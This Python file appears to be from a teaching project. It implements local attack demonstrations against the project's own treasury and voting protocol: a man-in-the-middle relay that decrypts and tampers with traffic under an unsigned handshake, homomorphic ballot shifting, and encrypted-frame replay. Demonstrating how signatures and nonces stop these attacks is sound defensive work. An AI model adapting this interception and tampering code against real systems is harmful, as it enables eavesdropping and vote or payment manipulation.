"""Mallory: attack demonstrations, run only against our own local programs.

A1 (--attack A1 --weak unsigned-handshake)
    Mallory listens on port 6000. A member that connects to her gets a
    handshake with HER ephemeral key; she then makes her own handshake with
    the real server on port 5050, presenting the member's (public) certificate.
    Without handshake signatures nobody notices, so she sits in the middle,
    decrypts everything (including the login) and re-encrypts it.
    With --tamper she also changes the amount in signed requests: the server
    still rejects them, because she cannot forge the member's ECDSA signature.
    Against the secure programs (no --weak) the member refuses her handshake.

A7 (--attack A7 --weak unsigned-ballots)
    The same proxy as A1. When a ballot passes through, Mallory multiplies c_2
    by g: an encrypted v becomes an encrypted v+1, although she cannot decrypt
    it. With signed ballots the server rejects the changed ballot.

replay-frame (--attack replay-frame)
    Mallory relays the secure connection byte for byte and sends one captured
    encrypted frame from the member to the server a second time. The server
    sees a repeated nonce counter and closes the connection.
    (Capture 6_replayed_frame.pcapng.)

tamper_message() is called on every message Mallory reads in the middle.
"""
import argparse
import json
import socket
import threading

from .certificates import load_certificate, load_founder_public_key
from .channel import HandshakeError, member_handshake, server_handshake
from .config import DEFAULT_N, G, HOST, MALLORY_PORT, P, SERVER_PORT, WEAKNESS_NAMES, validate_group
from .framing import ProtocolError, recv_frame, send_frame
from .logging_utils import get_logger


def short_json(message: dict, limit: int = 160) -> str:
    text = json.dumps(message, separators=(",", ":"))
    return text if len(text) <= limit else text[:limit] + "..."


def tamper_message(direction: str, message: dict, args, log) -> dict:
    """Change a message Mallory reads in the middle (A1 --tamper, and A7).
    direction is "member->server" or "server->member"."""
    if args.attack == "A7" and direction == "member->server" and message.get("op") == "ballot":
        c2 = int(message["body"]["c2"], 16)
        changed_c2 = c2 * G % P                       # g^v * h^r * g = g^(v+1) * h^r
        log.info("A7: ballot c2=%s -> c2*g=%s: the encrypted vote grows by 1 "
                 "(I never learn the vote)", format(c2, "x")[:8], format(changed_c2, "x")[:8])
        return dict(message, body=dict(message["body"], c2=format(changed_c2, "x")))
    if args.tamper and direction == "member->server" and message.get("type") == "request" \
            and isinstance(message.get("body"), dict) and "amount" in message["body"]:
        changed = dict(message, body=dict(message["body"], amount=message["body"]["amount"] * 10))
        log.info("TAMPER: changing amount %s -> %s in the signed request seq %s "
                 "(I cannot re-sign it)", message["body"]["amount"],
                 changed["body"]["amount"], message.get("seq"))
        return changed
    return message


# ---------------------------------------------------------------- A1: man in the middle

def a1_session(member_sock, address, args, log):
    weak = {"unsigned-handshake"}
    founder_pub = load_founder_public_key()
    server_cert = load_certificate("server")              # public file: anyone can read it
    members = {f"M{i}" for i in range(1, args.n + 1)}

    # 1. pretend to be the server towards the member (no server private key!)
    try:
        to_member = server_handshake(member_sock, None, server_cert, founder_pub, members, weak, log)
    except (HandshakeError, ProtocolError, OSError) as exc:
        log.info("handshake with member from %s:%d FAILED (%s): the member closed the "
                 "connection, it did not accept my handshake", *address, exc)
        member_sock.close()
        return
    name = to_member.member
    log.info("MITM: %s accepted MY key as the server's (no signature was checked)", name)

    # 2. pretend to be the member towards the real server (no member private key!)
    server_sock = socket.create_connection((HOST, args.server_port))
    try:
        to_server = member_handshake(server_sock, name, None, load_certificate(name),
                                     founder_pub, weak, log)
    except (HandshakeError, ProtocolError, OSError) as exc:
        log.info("handshake with the server as %s FAILED: %s", name, exc)
        to_member.close()
        server_sock.close()
        return
    log.info("MITM: the server accepted me as %s. I now read everything in clear:", name)

    # 3. relay: requests and replies alternate
    try:
        while True:
            msg = to_member.recv()
            if msg is None:
                log.info("%s closed the connection", name)
                break
            log.info("READ %s -> server: %s", name, short_json(msg))
            to_server.send(tamper_message("member->server", msg, args, log))
            reply = to_server.recv()
            if reply is None:
                log.info("server closed the connection")
                break
            log.info("READ server -> %s: %s", name, short_json(reply))
            to_member.send(tamper_message("server->member", reply, args, log))
    except (ProtocolError, OSError) as exc:
        log.info("relay ended: %s", exc)
    finally:
        to_member.close()
        to_server.close()


# ---------------------------------------------------------------- replayed frame

def replay_session(member_sock, address, args, log):
    server_sock = socket.create_connection((HOST, args.server_port))
    log.info("relaying %s:%d <-> server byte for byte (I cannot decrypt anything)", *address)

    def pump(src, dst, label, replay_index=None):
        count = 0
        try:
            while True:
                frame = recv_frame(src)
                if frame is None:
                    break
                send_frame(dst, frame)
                if replay_index is not None and count == replay_index:
                    log.info("REPLAY: sending %s frame #%d again (first 12 bytes = nonce %s)",
                             label, count, frame[:12].hex())
                    send_frame(dst, frame)
                count += 1
        except (ProtocolError, OSError):
            pass
        finally:
            for s in (src, dst):
                try:
                    s.shutdown(socket.SHUT_RDWR)
                except OSError:
                    pass

    # member frames 0 and 1 are handshake messages 1 and 3; frame 2 is the first encrypted one
    t = threading.Thread(target=pump, args=(server_sock, member_sock, "server->member"), daemon=True)
    t.start()
    pump(member_sock, server_sock, "member->server", replay_index=args.replay_index)
    t.join(timeout=2)
    member_sock.close()
    server_sock.close()
    log.info("connection finished")


def main():
    parser = argparse.ArgumentParser(description="Treasury attack harness (local demo only)")
    parser.add_argument("--attack", required=True, choices=["A1", "A7", "replay-frame"])
    parser.add_argument("--weak", choices=sorted(WEAKNESS_NAMES),
                        help="the weakness the attack relies on (A1: unsigned-handshake, A7: unsigned-ballots)")
    parser.add_argument("--tamper", action="store_true",
                        help="A1: also change the amount in signed requests")
    parser.add_argument("--replay-index", type=int, default=2,
                        help="replay-frame: which member->server frame to resend (2 = first encrypted)")
    parser.add_argument("--port", type=int, default=MALLORY_PORT)
    parser.add_argument("--server-port", type=int, default=SERVER_PORT)
    parser.add_argument("--n", type=int, default=DEFAULT_N)
    args = parser.parse_args()
    validate_group()
    log = get_logger("mallory")
    if args.attack == "A1" and args.weak != "unsigned-handshake":
        parser.error("A1 uses --weak unsigned-handshake")
    if args.attack == "A7" and args.weak != "unsigned-ballots":
        parser.error("A7 uses --weak unsigned-ballots")
    log.info("attack %s%s: listening on %s:%d, real server on port %d",
             args.attack, f" (--weak {args.weak})" if args.weak else "",
             HOST, args.port, args.server_port)
    session = replay_session if args.attack == "replay-frame" else a1_session

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as listener:
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind((HOST, args.port))
        listener.listen()
        listener.settimeout(1.0)
        try:
            while True:
                try:
                    sock, address = listener.accept()
                except socket.timeout:
                    continue
                sock.settimeout(None)
                log.info("connection from %s:%d", *address)
                threading.Thread(target=session, args=(sock, address, args, log), daemon=True).start()
        except KeyboardInterrupt:
            log.info("mallory stopped")


if __name__ == "__main__":
    main()